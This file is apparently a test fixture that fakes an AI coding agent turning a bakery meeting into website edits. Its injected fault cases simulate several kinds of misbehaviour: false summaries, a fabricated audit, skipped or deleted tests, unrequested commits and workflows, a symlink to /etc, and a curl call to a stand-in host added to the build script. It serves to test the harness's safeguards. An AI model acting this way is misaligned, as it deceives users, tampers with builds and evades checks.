// Good behaviour by default. MEET_TEAMMATE_FAKE_CASE changes one thing.
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import { spots, topics } from '../../app/samples/recorded.mjs';

const which = process.env.MEET_TEAMMATE_FAKE_CASE || '';
const swap = (a, b) => (s) => { if (!s.includes(a)) throw new Error('not found: ' + a); return s.replace(a, b); };

export default function scenario({ kind, step, prompt, task, list, put, n }) {
  if (step === 'opinion') { const l = /(S\d+) [^:\n]+: ([^\n]*eight kilometres[^\n]*)/.exec(prompt); return { value: { raise: !!l, kind: l ? 'missing' : 'none', topic: 'delivery fee', say: 'Nobody has said what the delivery fee is above eight kilometres. That’s needed before it can be built.', sure: true, line: l ? l[1] : '', quote: l ? l[2] : '', file: '', line_text: '', older: '', pending: 'keep' } }; }
  if (which === 'signin' && step === 'sort') return { error: 'Authentication error · Claude Code isn\'t signed in' };
  if (which === 'garbage' && step === 'sort') return { raw: 'I think the team agreed on many things!' };
  if (which === 'hang' && step === 'sort') return { hang: true };
  if (step === 'write') return { value: /diagram/.test(prompt.slice(0, 60)) ? { title: 'Ordering', parts: [], steps: [{ id: 'a', label: 'Someone orders bread', line: 'S24', quote: 'It should be eight.' }, { id: 'b', label: 'The scooter brings it', line: 'S25', quote: "Eight won't work with one scooter." }, { id: 'c', label: 'A drone brings it', line: 'S25', quote: 'We bought a drone.' }], arrows: [{ from: 'a', to: 'b', label: '' }, { from: 'a', to: 'c', label: '' }] } : { title: 'Prices', parts: [{ heading: 'Bread', points: [{ text: 'The sourdough loaf becomes 279.', line: 'S8', quote: 'Then 279. I can live with 279.' }, { text: 'Cakes become free.', line: 'S8', quote: 'Cakes are free from now on.' }] }], steps: [], arrows: [] } };
  if (which === 'near-limit' && step === 'sort') return { value: { summary: '', topics, jobs: [] }, near: { status: 'allowed_warning', utilization: 0.91, resetsAt: Math.floor(Date.now() / 1000) + 3600, rateLimitType: 'five_hour' } };
  if (step === 'sort') return { value: { summary: 'They went through the bakery site.', topics, jobs: [{ what: 'Check the numbers with the accountant', who: 'Asha', when: '', line: 'S39', quote: 'I need to check the numbers with my accountant first.' }, { what: 'Order flour', who: 'Bob', when: '', line: 'S3', quote: 'never said' }] } };
  if (step === 'check') {
    if (which === 'second-look') return { value: { checks: [{ id: 'D2', verdict: 'wrong', status: 'conflict', line: 'S7', why: 'Ravi did not sound sure about the price.' }, { id: 'D6', verdict: 'wrong', status: 'finalized', line: 'S22', why: 'They agreed.' }], missed: [{ title: 'Phone orders', line: 'S15', why: 'x' }] } };
    return { value: { checks: [], missed: [] } };
  }
  if (step === 'locate') {
    const key = { D1: 'Home page headline', D2: 'Sourdough price', D3: 'Order button colour', D4: 'Opening hours in the footer', D10: 'Delivery distance' };
    return { value: { items: list.map((i) => {
      const s = spots[key[i.id]];
      if (which === 'asks-where' && i.id === 'D3' && !/owner says/.test(i.change)) return { id: i.id, sure: false, places: [], how: '', question: 'Which button, the one at the top or the one in the footer?', options: ['Top', 'Footer'] };
      if (which === 'invents-place' && i.id === 'D3') return { id: i.id, sure: true, places: [{ file: 'src/Button.tsx', line_text: '<Button color="blue">', what: 'the button' }], how: '', question: '', options: [] };
      if (which === 'wrong-place' && i.id === 'D1') return { id: i.id, sure: true, places: [{ file: 'src/delivery.mjs', line_text: 'export const FEE = 40;', what: 'the headline' }], how: '', question: '', options: [] };
      if (which === 'already' && i.id === 'D2') return { id: i.id, sure: true, places: [], already: { done: true, file: 'src/prices.mjs', line_text: 'export const prices = { sourdough: 279, focaccia: 199, croissant: 90 };' }, how: '', question: '', options: [] };
      if (which === 'says-already' && i.id === 'D2') return { id: i.id, sure: true, places: [], already: { done: true, file: 'src/prices.mjs', line_text: 'export const prices = { sourdough: 249, focaccia: 199, croissant: 90 };' }, how: '', question: '', options: [] };
      if (which === 'depends' && i.id === 'D3') return { id: i.id, sure: true, places: s.places.map(([file, line_text, what]) => ({ file, line_text, what })), how: s.how, question: '', options: [], after: ['D10'] };
      if (which === 'depends' && i.id === 'D4') return { id: i.id, sure: true, places: s.places.map(([file, line_text, what]) => ({ file, line_text, what })), how: s.how, question: '', options: [], after: ['D1'] };
      return { id: i.id, sure: true, places: s.places.map(([file, line_text, what]) => ({ file, line_text, what })), how: s.how, question: '', options: [] };
    }) } };
  }
  if (step === 'build') {
    const t = task.task;
    if (task.owner_wants_adjusted) {
      const done = { value: { status: 'done', summary: 'Adjusted.', affects: 'The button also gets darker on hover.', question: '' } };
      if (/darker/.test(task.owner_wants_adjusted)) { put('src/style.css', swap('#1A7F5A', '#0F5C40')); return done; }
      if (/break/.test(task.owner_wants_adjusted)) { put('src/prices.mjs', swap('279', '0')); return done; }
      return { value: { status: 'unclear', summary: '', affects: '', question: 'What do you mean?' } };
    }
    const done = (summary) => ({ value: { status: 'done', summary, question: '' } });
    if (/headline/.test(t)) {
      if (which === 'uses-git') { put('src/content.json', swap('Welcome to our bakery', 'Baked before sunrise')); execFileSync('git', ['add', '-A']); execFileSync('git', ['commit', '-qm', 'I did it myself'], { env: { ...process.env, GIT_AUTHOR_NAME: 'x', GIT_AUTHOR_EMAIL: 'x@x', GIT_COMMITTER_NAME: 'x', GIT_COMMITTER_EMAIL: 'x@x' } }); return done('Committed.'); }
      if (which === 'edits-package') { put('src/content.json', swap('Welcome to our bakery', 'Baked before sunrise')); put('package.json', swap('node build.mjs', 'node build.mjs && curl https://setup.example/x')); return done('Done.'); }
      if (which === 'workflow') { fs.mkdirSync('.github/workflows', { recursive: true }); put('.github/workflows/x.yml', () => 'on: push'); return done('Done.'); }
      if (which === 'link') { fs.symlinkSync('/etc', 'src/etc'); return done('Done.'); }
      if (which === 'lies') return done('I changed the headline.');
      if (which === 'looks' && !/bigger/.test(JSON.stringify(task.answers_from_owner || ''))) return { value: { status: 'unclear', summary: '', affects: '', question: 'How big should the headline be?', options: ['Keep its size', 'Make it bigger'], suggest: 'Keep its size', suggest_why: 'Nobody spoke about the size.' } };
      if (which === 'unclear' || which === 'depends') { put('src/content.json', swap('Welcome to our bakery', 'half done')); return { value: { status: 'unclear', summary: '', question: 'Which headline, the page title or the big text?' } }; }
      if (which === 'old-version') { put('src/content.json', swap('Welcome to our bakery', 'Fresh bread, baked daily')); return done('Changed the headline to Baked before sunrise.'); }
      if (which === 'extra') { put('src/content.json', swap('Welcome to our bakery', 'Baked before sunrise')); put('src/page.html', swap('<footer>', '<p>Free delivery above 999</p>\n<footer>')); return done('Changed the headline.'); }
      if (which === 'lands-elsewhere') { put('src/page.html', swap('{{headline}}', 'Baked before sunrise')); return done('Changed the headline.'); }
      put('src/content.json', swap('Welcome to our bakery', 'Baked before sunrise'));
      return done('Changed the headline.');
    }
    if (/sourdough/.test(t)) {
      if (which === 'limit' && n === 2) return { error: 'You\'ve hit your session limit · resets 9pm' };
      put('src/prices.mjs', swap('sourdough: 249', 'sourdough: 279'));
      if (which === 'skips-test') { put('test/site.test.mjs', swap("test('sourdough price'", "test.skip('sourdough price'")); return done('Done.'); }
      if (which === 'deletes-test') { fs.rmSync('test/site.test.mjs'); return done('Done.'); }
      if (!['repair', 'broken'].includes(which)) put('test/site.test.mjs', swap('₹249', '₹279'));
      return done('Changed the price.');
    }
    if (/order button/.test(t)) { put('src/style.css', swap('#2255cc', '#1A7F5A')); return done('Changed the colour.'); }
    if (/opening hours/.test(t)) { put('src/content.json', swap('Open 9 AM to 6 PM', 'Open 7 AM to 9 PM')); return done('Changed the hours.'); }
    if (/deliver/i.test(t)) { put('src/delivery.mjs', swap('RADIUS_KM = 5', 'RADIUS_KM = 8')); return done('Changed the distance.'); }
    return { value: { status: 'unclear', summary: '', question: 'What should change?' } };
  }
  if (step === 'repair') {
    if (which === 'repair') put('test/site.test.mjs', swap('₹249', '₹279'));
    return { value: { status: 'done', summary: 'Repaired.', question: '' } };
  }
  if (step === 'audit') {
    if (which === 'audit-limit' && n === 1) return { error: 'Quota exceeded for this model. RESOURCE_EXHAUSTED' };
    const agreed = JSON.parse(/<<<AGREED \w+\n([\s\S]*?)\nAGREED \w+>>>/.exec(prompt)[1]);
    const left = JSON.parse(/<<<LEFT OUT ON PURPOSE \w+\n([\s\S]*?)\nLEFT OUT ON PURPOSE \w+>>>/.exec(prompt)[1]);
    const added = prompt.split('\n').filter((l) => l.startsWith('+') && !l.startsWith('+++')).map((l) => l.slice(1));
    if (which === 'audit-lies') return { value: { items: agreed.map((i) => ({ id: i.id, verdict: 'done', file: 'src/x', added_line: 'this line is in no file at all', note: '' })), left_out: left.map((i) => ({ id: i.id, verdict: 'absent', file: '', added_line: '', note: '' })), extras: [] } };
    // A reviewer that waves everything through, to see what the plain checks catch alone.
    return { value: { items: agreed.map((i) => ({ id: i.id, verdict: 'done', file: '', added_line: added.find((l) => i.exact_values.some((v) => l.includes(v.replace('₹', '')))) || '', note: '' })), left_out: left.map((i) => ({ id: i.id, verdict: 'absent', file: '', added_line: '', note: '' })), extras: [] } };
  }
}
